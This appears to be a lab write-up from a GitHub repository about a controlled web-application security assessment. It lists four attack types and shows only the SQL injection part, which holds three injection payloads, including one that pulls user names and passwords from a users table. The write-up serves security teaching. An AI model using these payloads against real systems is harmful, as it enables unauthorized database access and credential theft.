This report documents a controlled security assessment focusing on the exploitation and mitigation of common web application vulnerabilities. The primary objective is to simulate a real-world attack lifecycle, demonstrating the severity of input validation errors and the resulting impact on system integrity and confidentiality.

The simulation isolates four distinct attack vectors commonly found in insecure legacy and modern applications:

SQL Injection (SQLi): Demonstrating unauthorized database access and data exfiltration.

Cross-Site Scripting (XSS): illustrating client-side attacks and session hijacking.

Command Injection: Executing arbitrary system commands on the host server.

Local File Inclusion (LFI): Attempting to read sensitive system files outside the web root.


SQL Injection
First, input into the form:
' UNION SELECT first_name, password FROM users #
<img width="913" height="426" alt="image" src="https://github.com/user-attachments/assets/b6849885-49c7-477c-9479-2d67b45c10c8" />


or
' UNION SELECT null, database() #
<img width="923" height="429" alt="image" src="https://github.com/user-attachments/assets/deb805ad-4373-4a5f-a123-1326da1ae9cd" />

or a basic SQLi
' OR '1'='1
<img width="918" height="428" alt="image" src="https://github.com/user-attachments/assets/90fe2d16-751f-4d76-a964-a6473824c068" />
